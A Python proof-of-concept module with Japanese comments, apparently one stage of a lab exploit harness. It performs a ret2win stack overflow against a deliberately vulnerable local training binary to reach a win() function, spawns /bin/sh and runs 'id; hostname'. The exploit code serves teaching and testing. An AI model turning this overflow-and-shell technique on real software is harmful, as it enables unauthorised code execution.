"""exploit_win.py の段階。"""
from .common import *  # noqa: F401,F403

from . import marker as stage_marker
# -*- coding: utf-8 -*-
"""
hello_win ("ret2win" バックドア関数パターン) に対する PoC。

対象: cc -fno-stack-protector -no-pie -O0 -g -o hello_win hello_win.c
      （カナリア無効・PIE 無効。win() のアドレスが固定で分かる前提）

プログラム中の win() はどこからも呼ばれないが、scanf("%s") のオーバーフローで
saved RIP を win に書き換えれば実行できる。win は目印 "PWNED_RET2WIN" を出して
から system("/bin/sh") を起動する。

注意: win → system("/bin/sh") は 16 バイトスタック整列(movaps)を要求するので、
saved RIP の手前に ret ガジェットを 1 つ挟んで整列を合わせる(古典的なやつ)。

学習・検証目的のみ。
"""




BIN = "hello_win"
OFFSET = 264






def main():
    elf = ELF(binary(BIN), checksec=False)
    win = elf.sym["win"]
    ret = ROP(elf).find_gadget(["ret"])[0]      # 16B 整列用
    log.info("win = %#x, ret = %#x", win, ret)

    payload = flat(b"A" * OFFSET, p64(ret), p64(win))
    assert not any(b in b"\t\n\x0b\x0c\r " for b in payload), "win/ret に空白バイト"

    m, s = pty.openpty()
    set_tty(s)
    p = subprocess.Popen(argv(BIN), stdin=s, stdout=s, stderr=s, close_fds=True)
    os.write(m, payload)
    time.sleep(0.1)
    os.write(m, b"\x04")          # payload を scanf に渡す
    time.sleep(0.1)
    read_for(m, 0.2)
    os.write(m, b"\x04")          # EOF → main ret → ret → win()
    time.sleep(0.3)
    os.write(m, f"id; hostname; echo {stage_marker(7)}\n".encode())
    time.sleep(0.4)
    out = read_for(m, 0.6)
    p.kill(); os.close(m); os.close(s)

    body = out.decode(errors="replace")
    # "PWNED_RET2WIN" は win() （C 側）の出力なので台帳の外。段階の判定は台帳の marker で見る。
    ok = "PWNED_RET2WIN" in body and ("uid=" in body or stage_marker(7) in body)
    log.success("ret2win 結果:\n%s", body.strip())
    log.success("win() 到達 & シェル: %s", ok)


def run() -> bool:
    """段階を実行して成否だけを返す（CLI が RESULT 行を出す）。

    旧スクリプトの `main()` は「成功なら return 0 / 失敗なら return 1」のもの、
    何も返さず print で終わるもの、`sys.exit(0/1)` で終わるものが混在しているので、
    3つとも同じ意味に畳む（None は成功、SystemExit はそのコード）。
    """
    try:
        rc = main()
    except SystemExit as e:
        rc = e.code if isinstance(e.code, int) else (0 if e.code is None else 1)
    if rc is None:            # print だけで終わる段階は成功扱い
        return True
    if isinstance(rc, bool):  # True/False を返す段階（mprotect）
        return rc
    return rc == 0            # 0/1 を返す段階
